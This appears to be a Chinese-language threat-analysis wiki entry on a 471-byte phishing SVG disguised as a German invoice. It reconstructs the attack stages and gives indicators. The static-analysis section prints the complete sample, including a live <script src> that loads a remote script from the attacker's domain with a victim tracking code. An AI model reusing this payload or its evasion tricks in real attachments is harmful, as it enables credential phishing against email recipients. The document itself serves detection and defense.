# [sample] WebPhish_SVG_GermanInvoice471B_9966344d：471 字节零文本 SVG foreignObject 外部脚本加载跳转载体样本

* **攻击类型**：Web 凭据钓鱼（Credential Phishing）· 极简 SVG `<foreignObject>` 外部脚本加载与零正文载体规避
* **活跃时间与地区**：2026-02-10（MalwareBazaar 首次捕获）· 德语区财务发票场景 · 单包离线实样（471 字节）
* **涉事软件与样本**：
  * **诱饵文件名（原始捕获元数据）**：`6014_25-006327RP_Rechnung_Quittung_Gutschrift_(Normalpapier)_Firma_1.svg`（伪装德语发票/收据/贷项通知单）
  * **恶意家族**：`SVG-MicroRedirectPhish`
  * **外域脚本地址**：`https://tomswyers[.]com/?u=s4xy7qaxx2hlwzxcrde2rha`
  * **样本 SHA-256**：`9966344d07d7e6363260d0b8330d67fedc108efc79d462ab9919bbfdbce71622`
  * **本地样本总库路径**：`样本总库_All_Samples/02_密码框诱导_Credential_Phishing/Web/malicious_samples/raw_archives/SVG-MicroRedirectPhish_9966344d07d7_9966344d07d7e6363260d0b8330d67fedc108efc79d462ab9919bbfdbce71622.zip`、`样本总库_All_Samples/02_密码框诱导_Credential_Phishing/Web/malicious_samples/payloads/SVG-MicroRedirectPhish_9966344d07d7e636.svg`

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：德语发票文件名伪装与零可见正文 SVG 打开

* **行为序列与强迫交互**：
  1. 攻击者通过电子邮件向目标投递仅 **471 字节**的 SVG 附件（原始报告记录文件名为 `6014_25-006327RP_Rechnung_Quittung_Gutschrift_(Normalpapier)_Firma_1.svg`），利用“发票（Rechnung）/ 收据（Quittung）/ 贷项通知单（Gutschrift）”等高度逼真的德语财务凭证命名诱导收件人点击打开。
  2. 该 SVG 文件内部**没有任何可见文本、图形绘制或品牌标识**，彻底剥离了传统的正文诱饵页，使邮件网关的内容分类器与文本检测规则无法从附件内容中提取恶意语义（注：本地样本为空白壳载体，下图为同类商务审批发票前置诱饵页的同序列界面参照）。
* **真实诱骗原话 / 界面文案**：本离线 SVG 文件体本身零可见文本，仅依靠邮件附件命名中的德语财务词汇 `"Rechnung / Quittung / Gutschrift (Normalpapier)"`（中文直译：「发票 / 收据 / 贷项通知单（普通纸张）」）建立诱饵上下文。

![阶段 1 实景（同序列界面参照 · 伪造商务审批发票前置诱饵页）：在同类文档诱饵流程中，前端页面常展示带有红色 APPROVED 印章的模糊扫描件，叠加红色 PDF 图标、“Secured PDF Online Document”标题与蓝色“View On Adobe”按钮诱导进一步点击](../../assets/samples/web/2b2185b4b4e1_offline_browser.png)

#### 阶段 2：`<foreignObject>` 嵌套 XHTML 加载外域追踪脚本

* **行为序列与强迫交互**：
  1. 受害者在本地浏览器打开该 `.svg` 附件后，SVG 根节点下的 `<foreignObject>` 容器立即渲染全屏 XHTML `<body>`。
  2. `<body>` 内的 `<script src="https://tomswyers[.]com/?u=s4xy7qaxx2hlwzxcrde2rha"></script>` 在无任何用户点击或等待的情况下自动发起外域请求，携带 23 位个体追踪码 `?u=s4xy7qaxx2hlwzxcrde2rha` 从 `tomswyers[.]com` 拉取远端脚本执行后续渲染或跨站跳转。
* **真实诱骗原话 / 界面文案**：本阶段为无 UI 自动脚本加载，SVG 内部无任何交互提示文案。

#### 阶段 3：远端动态渲染文档解锁登录框（同序列界面参照）

* **行为序列与强迫交互**：
  1. 外域脚本加载后，在同类 SVG 外部脚本加载式钓鱼套件中，远端服务会向当前浏览器窗口注入遮罩底层模糊单据的高仿 Adobe PDF / 企业邮箱登录模态框，要求受害者输入邮箱密码以“解锁查看加密账单”。
  2. 本地 471 字节样本仅作为跳转载体，不包含落地页 HTML 源码与 `<input type="password">` 控件，下图为同序列文档解锁登录模态框参照。
* **真实诱骗原话 / 界面文案**：本地离线 SVG 未包含远端落地页源码；同序列参照弹窗文案为 `"ADOBE PDF — SIGN IN TO VIEW DOCUMENT"`（中文直译：「ADOBE PDF — 登录以查看文档」）。

![阶段 3 实景（同序列界面参照 · 动态挂载/重定向展开的文档解锁密码模态框）：模糊发票底图上弹出“ADOBE PDF — SIGN IN TO VIEW DOCUMENT”提示框，含预填邮箱、Password 输入框与红色 View Document 按钮](../../assets/samples/web/db7d62a6f2ef_offline_browser.png)

---

### 真实样本静态逆向与代码对抗特征

* **471 字节极简全量代码**：全文件仅 10 行 XML/SVG 代码，无 `<text>`、`<path>`、`<image>` 等视觉元素，完全依靠 `<foreignObject>` 桥接 XHTML 命名空间直接执行 `<script src>`，并在注释中留有 25 位随机填充串（`51xdhx42tth9x4skxmd6b89e3`）用于变更文件哈希：

```xml
<?xml version="1.0" encoding="UTF-8"?>
<svg xmlns="http://www.w3.org/2000/svg" width="100%" height="100%">
  <foreignObject class="node" x="0" y="0" width="100%" height="100%">
    <body xmlns="http://www.w3.org/1999/xhtml">
      <!-- 51xdhx42tth9x4skxmd6b89e3 -->
      <meta name="viewport" content="width=device-width, initial-scale=1.0"/>
      <script src="https://tomswyers.com/?u=s4xy7qaxx2hlwzxcrde2rha"></script>
    </body>
  </foreignObject>
</svg>
```

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：
  * 无外部权威网页报告链接（本档案为 MalwareBazaar 在野捕获离线样本逆向分析归档；关联母事件：[企业语音留言与DocuSign电子签SVG走私钓鱼及假MDM静默纳管](./%5B%E4%BA%8B%E4%BB%B6%5D%20%E4%BC%81%E4%B8%9A%E8%AF%AD%E9%9F%B3%E7%95%99%E8%A8%80%E4%B8%8EDocuSign%E7%94%B5%E5%AD%90%E7%AD%BESVG%E8%B5%B0%E7%A7%81%E9%92%93%E9%B1%BC%E5%8F%8A%E5%81%87MDM%E9%9D%99%E9%BB%98%E7%BA%B3%E7%AE%A1.md)）
* **真实下载样本**：
  * 样本池：`MalwareBazaar_Live`（捕获日期 `2026-02-10`）
  * SHA-256：`9966344d07d7e6363260d0b8330d67fedc108efc79d462ab9919bbfdbce71622`
  * 本地样本总库（原始压缩包）：`样本总库_All_Samples/02_密码框诱导_Credential_Phishing/Web/malicious_samples/raw_archives/SVG-MicroRedirectPhish_9966344d07d7_9966344d07d7e6363260d0b8330d67fedc108efc79d462ab9919bbfdbce71622.zip`
  * 本地样本总库（解包载荷）：`样本总库_All_Samples/02_密码框诱导_Credential_Phishing/Web/malicious_samples/payloads/SVG-MicroRedirectPhish_9966344d07d7e636.svg`
  * 语料归档路径：[9966344d07d7e6363260d0b8330d67fedc108efc79d462ab9919bbfdbce71622.svg](file:///C:/my_huawei/端安全检测智能体/诱骗类调研wiki/corpus/samples/unpacked/9966344d07d7e636/9966344d07d7e6363260d0b8330d67fedc108efc79d462ab9919bbfdbce71622.svg) / [9966344d07d7e6363260d0b8330d67fedc108efc79d462ab9919bbfdbce71622.zip](file:///C:/my_huawei/端安全检测智能体/诱骗类调研wiki/corpus/samples/raw/9966344d07d7e636/9966344d07d7e6363260d0b8330d67fedc108efc79d462ab9919bbfdbce71622.zip)
